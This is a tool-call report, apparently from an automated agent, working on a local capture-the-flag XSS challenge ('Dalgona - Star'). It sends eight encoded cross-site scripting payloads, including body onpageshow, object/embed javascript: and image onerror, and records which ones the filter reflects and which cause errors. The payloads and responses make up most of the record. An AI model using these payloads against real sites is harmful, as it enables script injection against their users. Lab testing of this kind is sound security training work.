# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-1
- **Identifier**: xss_filter_mapping_round3
- **Call ID**: 3EbvhWTLeeG4kFsXZCyYw6GyVXm

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32857
concurrent: 8
delay-seconds: 0
https: auto
max-body-size: 8192
method: GET
paths: |-
    /page?name=%3Cbody%20onfocus=alert('XSS')%20autofocus%3E
    /page?name=%3Cbody%20onpageshow=alert('XSS')%3E
    /page?name=%3Cobject%20data=javascript:alert('XSS')%3E
    /page?name=%3Cembed%20src=javascript:alert('XSS')%3E
    /page?name=%3Cstyle%20onload=alert('XSS')%3E
    /page?name=%3Ckeygen%20autofocus%20onfocus=alert('XSS')%3E
    /page?name=%3Cimage%20src=x%20onerror=alert('XSS')%3E
    /page?name=%3Cform%20action=javascript:alert('XSS')%3E%3Cbutton%3EXSS%3C/button%3E%3C/form%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 8
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [8/8] /page?name=%3Cform%20action=javascript:alert('XSS')%3E%3Cbutton%3EXSS%3C/button%3E%3C/form%3E -> Status: 200, Size: 911 bytes
[info] [3/8] /page?name=%3Cobject%20data=javascript:alert('XSS')%3E -> Status: 200, Size: 918 bytes
[info] [4/8] /page?name=%3Cembed%20src=javascript:alert('XSS')%3E -> Status: 200, Size: 918 bytes
[info] [5/8] /page?name=%3Cstyle%20onload=alert('XSS')%3E -> Status: 200, Size: 918 bytes
[info] [1/8] /page?name=%3Cbody%20onfocus=alert('XSS')%20autofocus%3E -> Status: 500, Size: 290 bytes
[info] [6/8] /page?name=%3Ckeygen%20autofocus%20onfocus=alert('XSS')%3E -> Status: 500, Size: 290 bytes
[info] [2/8] /page?name=%3Cbody%20onpageshow=alert('XSS')%3E -> Status: 200, Size: 938 bytes
[info] [7/8] /page?name=%3Cimage%20src=x%20onerror=alert('XSS')%3E -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 8, Success: 8, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-27201137.txt
[info] === Batch HTTP Request Results ===
Total Requests: 8
Successful: 8
Filtered: 0
Errors: 0

--- Request #8 ---
Path: /page?name=%3Cform%20action=javascript:alert('XSS')%3E%3Cbutton%3EXSS%3C/button%3E%3C/form%3E
Status: 200
Size: 911 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Wed, 03 Jun 2026 04:16:43 GMT
Content-Length: 911


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    XSS
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Cobject%20data=javascript:alert('XSS')%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Wed, 03 Jun 2026 04:16:43 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%3Cembed%20src=javascript:alert('XSS')%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Wed, 03 Jun 2026 04:16:43 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3Cstyle%20onload=alert('XSS')%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Wed, 03 Jun 2026 04:16:43 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%3Cbody%20onfocus=alert('XSS')%20autofocus%3E
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Wed, 03 Jun 2026 04:16:43 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #6 ---
Path: /page?name=%3Ckeygen%20autofocus%20onfocus=alert('XSS')%3E
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Wed, 03 Jun 2026 04:16:43 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #2 ---
Path: /page?name=%3Cbody%20onpageshow=alert('XSS')%3E
Status: 200
Size: 938 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Wed, 03 Jun 2026 04:16:43 GMT
Content-Length: 938


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <body onpageshow=alert('XSS')>
                </form>
            </div>
        </div>
    </html>


--- Request #7 ---
Path: /page?name=%3Cimage%20src=x%20onerror=alert('XSS')%3E
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Wed, 03 Jun 2026 04:16:43 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 8      /page?name=%3Cform%20action=javascript:alert(...   200      911       
[info] 3      /page?name=%3Cobject%20data=javascript:alert(...   200      918       
[info] 4      /page?name=%3Cembed%20src=javascript:alert('X...   200      918       
[info] 5      /page?name=%3Cstyle%20onload=alert('XSS')%3E       200      918       
[info] 1      /page?name=%3Cbody%20onfocus=alert('XSS')%20a...   500      290       
[info] 6      /page?name=%3Ckeygen%20autofocus%20onfocus=al...   500      290       
[info] 2      /page?name=%3Cbody%20onpageshow=alert('XSS')%3E    200      938       
[info] 7      /page?name=%3Cimage%20src=x%20onerror=alert('...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
